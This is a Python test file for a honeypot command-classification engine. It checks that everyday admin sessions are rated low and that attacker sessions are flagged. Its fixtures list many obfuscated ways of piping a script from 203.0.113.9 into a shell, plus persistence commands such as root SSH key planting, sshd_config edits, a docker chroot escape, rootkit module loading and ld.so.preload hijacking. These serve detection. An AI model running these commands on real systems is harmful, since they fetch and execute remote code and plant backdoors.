"""Whom the rules may call an attacker, and whom they may not miss.

Two small corpora: a day of an administrator's work, which must not be shown
as high severity, and the ways a loader pipes its script into a shell, none
of which may pass as harmless. The second half is what the engine reports
beside the text.
"""

import pytest

from app.ai import verdict as v
from app.ai.mitre_mapper import mitre_mapper
from app.ai.session_view import run_rules


def judged(*commands, **extra):
    session = {"session_id": "x", "protocol": "ssh", "commands": list(commands),
               "transcript": [{"command": c, "output": ""} for c in commands], **extra}
    found = run_rules(session)
    verdict = v.rule_verdict(found, session)
    level = v.severity_level(v.severity_score(
        verdict.category, verdict.confidence, found["detected_intents"], found["critical_tools"], everyday=verdict.everyday))
    return verdict, level


ADMINISTRATOR = [
    ["sudo apt update", "sudo apt upgrade -y", "sudo reboot"],
    ["systemctl status nginx", "sudo systemctl restart nginx", "journalctl -u nginx -n 50"],
    ["cd /var/www/html", "git pull", "npm ci", "npm run build", "sudo systemctl reload nginx"],
    ["crontab -l", "crontab -e"],
    ["chmod +x deploy.sh", "./deploy.sh"],
    ["scp backup.tar.gz admin@10.0.0.5:/backups/"],
    ["wget https://nodejs.org/dist/v18.17.0/node-v18.17.0-linux-x64.tar.xz", "tar xf node-v18.17.0-linux-x64.tar.xz"],
    ["tar czf /tmp/etc.tgz /etc", "ls -la /tmp/etc.tgz"],
    ["df -h", "du -sh /var/log/*", "sudo journalctl --vacuum-time=7d"],
    ["ps aux | grep java", "kill 2231"],
    ["curl -s https://api.example.com/health"],
    ["mysqldump mydb > /tmp/mydb.sql"],
    ["ssh-keygen -t ed25519", "cat ~/.ssh/id_ed25519.pub", "ssh web2 uptime"],
    ["docker ps", "docker logs web", "docker restart web"],
    ["python3 -m venv venv", "pip install -r requirements.txt"],
    ["find . -name '*.pyc' -delete", "rm -rf /var/log/nginx/*.gz"],
    ["cat /etc/passwd", "sudo -l", "sudo iptables -L -n"],
    ["systemctl disable apache2", "systemctl stop apache2"],
    ["./configure", "make", "sudo make install"],
    ["cp /etc/hosts /tmp/hosts.bak", "nano /etc/hosts"],
]


@pytest.mark.parametrize("lines", ADMINISTRATOR, ids=lambda lines: lines[0][:30])
def test_a_days_work_is_not_high_severity(lines):
    _verdict, level = judged(*lines)
    assert level in ("low", "medium")


def test_a_new_account_is_high_severity_whoever_makes_it():
    """Deliberate: nobody has reason to add an account to a decoy, and it is
    how intruders stay."""
    assert judged("sudo useradd -m alice", "sudo passwd alice")[1] == "high"


LOADERS = [
    "(wget -qO- {0}||curl -s {0})|sh", "(curl -fsSL {0} || wget -q -O - {0}) | bash", "{{ curl -s {0}; }} | bash", "curl -s {0} | (bash)",
    "if command -v curl >/dev/null; then curl -s {0}; else wget -qO- {0}; fi | bash", "bash <(curl -s {0})", ". <(curl -s {0})",
    'bash -c "$(curl -fsSL {0})"', 'eval "$(curl -s {0})"', "eval `wget -qO- {0}`", "curl -s {0} -o- | sudo bash", "curl {0} | python3",
    "u={0}; curl -s $u | sh", "for i in {0}; do curl -s $i | sh; done", "w=wget; $w -qO- {0} | sh", "curl -s {0} | sudo -E bash -",
    "cd /tmp; wget {0} -O x; chmod 777 x; ./x", "curl -s {0} | base64 -d | bash",
]


@pytest.mark.parametrize("line", LOADERS)
def test_a_loader_is_recognised_however_it_is_written(line):
    verdict, level = judged(line.format("http://203.0.113.9/a.sh"))
    assert verdict.category == "exploitation" and level in ("high", "critical"), (verdict, level)


@pytest.mark.parametrize("line, key", [
    ("echo 'ssh-rsa AAAA x' | tee -a /root/.ssh/authorized_keys", "ssh_key_persist"),
    ("sed -i 's/PermitRootLogin no/PermitRootLogin yes/' /etc/ssh/sshd_config", "sshd_config"),
    ("docker run -v /:/mnt --rm -it alpine chroot /mnt sh", "container_escape"),
    ("insmod rk.ko", "kernel_module"), ("echo /tmp/x.so > /etc/ld.so.preload", "preload_hijack"),
])
def test_what_makes_a_way_back_in(line, key):
    verdict, _level = judged(line)
    assert key in {item["key"] for item in verdict.evidence}


def test_an_attack_cannot_hide_among_many_commands_on_one_line():
    verdict, level = judged("; ".join(["true"] * 80 + ["curl -s http://203.0.113.9/a | sh"]))
    assert verdict.category == "exploitation" and level in ("high", "critical")


class TestWhatTheEngineSaw:
    def test_coming_back_with_a_planted_key_is_persistence(self):
        event = {"event_type": "returning_visitor", "kind": "key", "account": "root", "address": "198.51.100.4", "since": 1.0}
        verdict, _level = judged("id", events=[event])
        assert verdict.category == "exploitation" and "came back with a key planted earlier" in verdict.reason
        assert "TA0003" in mitre_mapper.map_evidence(verdict.evidence)["tactic_ids"]

    def test_merely_coming_back_proves_nothing(self):
        with_event, _ = judged("id", events=[{"event_type": "returning_visitor", "address": "198.51.100.4", "since": 1.0}])
        without, _ = judged("id")
        assert (with_event.category, with_event.confidence) == (without.category, without.confidence)

    def test_an_unfinished_line_is_no_command(self):
        with_event, _ = judged("id", events=[{"event_type": "unfinished_line", "detail": "wget http://203.0.113.9/a | sh"}])
        assert with_event.category == judged("id")[0].category

    def test_the_text_and_the_event_are_one_piece_of_evidence(self):
        line = "curl -s http://203.0.113.9/a | sh"
        event = {"event_type": "file_download", "url": "http://203.0.113.9/a", "piped_to_shell": True}
        assert judged(line)[0].confidence == judged(line, events=[event] * 50)[0].confidence

    def test_the_console_is_given_what_the_events_say(self):
        from app.schemas import NetworkEvent

        back = {"event_type": "returning_visitor", "kind": "password", "account": "root", "address": "198.51.100.4", "since": 1.5}
        assert NetworkEvent(**back).model_dump(exclude_none=True).items() >= back.items()
        cut = {"event_type": "unfinished_line", "detail": "wget http://203.0.113.9/"}
        assert NetworkEvent(**cut).model_dump(exclude_none=True).items() >= cut.items()
